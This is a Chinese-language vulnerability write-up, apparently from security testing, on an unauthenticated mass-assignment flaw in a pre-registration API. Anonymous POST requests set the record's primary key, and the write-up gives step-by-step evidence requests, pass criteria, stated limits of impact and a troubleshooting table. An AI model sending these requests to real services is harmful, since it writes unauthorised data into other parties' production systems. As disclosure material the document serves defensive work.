# Genial pre-cadastro：匿名 mass assignment 写入任意主键

## 端点
```
POST /api/v1/Cadastro/pre-cadastro
Host: <product>.production.api.<org>
Content-Type: application/json
（无 Cookie / JWT / X-Hash）
```

## 请求体直接映射整实体
DTO `PreCadastroRequestFrontDTO` 约 89 字段，含服务端管理字段：
`idPreCadastroPf`、`chaveCadastro`、`dtPreCadastroPf`、`situacao`、`notaSerasa`、`decisaoSerasa` 等。

## 证据链
```
# W1 匿名写入并指定主键
POST {"idCpf":"<新CPF>","nmCliente":"SEC TEST A",
      "txEmailPrimario":"sec-test-a@example.com","idPreCadastroPf":999999}
→ HTTP 202, 2001B, "idPreCadastroPf":999999,
  "dtPreCadastroPf":"2026-11-14T03:27:24.2984313-03:00"

# W2 字段被真实绑定（类型错触发 Newtonsoft 反序列化错误）
POST 同 body，idPreCadastroPf:"zzz-sec-test"
→ HTTP 400 {"input":{"idPreCadastroPf":[
   "Could not convert string to integer: zzz-sec-test. Path 'idPreCadastroPf', line 1, position 137."]}}

# W3 DB 回读：同 CPF、改 nmCliente、不带主键
POST {"idCpf":"<新CPF>","nmCliente":"SEC TEST A CHANGED",
      "txEmailPrimario":"sec-test-a@example.com"}
→ HTTP 202，仍 "idPreCadastroPf":999999、nmCliente 仍 "SEC TEST A"，
  时间戳仅毫秒位不同
→ 主键值已持久化；接口为按 CPF get-or-create，不应用新字段

# W4 另一 CPF 也用 999999 → 202（主键无唯一约束）

# W5 读面不可见
GET /pre-cadastro?CPFCNPJ=<新CPF> → 404 "Dados não encontrado."
GET /pre-cadastro?Email=sec-test-a@example.com → 404
```

## 判据
1. 无认证 POST 得 202；
2. 客户端指定的 `idPreCadastroPf` 原样回显；
3. 传非法类型触发字段级绑定错误 → 该字段确实参与反序列化；
4. 后续不带该字段的请求仍回同值 → 已落库，不是仅回显。

## 边界（如实）
- 按 CPF get-or-create：二次提交不应用新 `nmCliente`；
- 主键无唯一约束，多个记录可共用同一值；
- 匿名写入的记录在 GET 读面 404，无法读回；
→ 未证实“以主键指向并改写他人已有记录”，影响限于匿名注入带任意主键值的记录。

## 失败排查
| 现象 | 原因 |
|---|---|
| 401 / 400 X-Hash required | 端点已加鉴权 |
| 415 | 缺 Content-Type: application/json |
| 400 其他字段 | 最小 body 缺必填字段，从 swagger/bundle 补齐 |
| 202 但主键未回显 | DTO 版本变化，字段名被改 |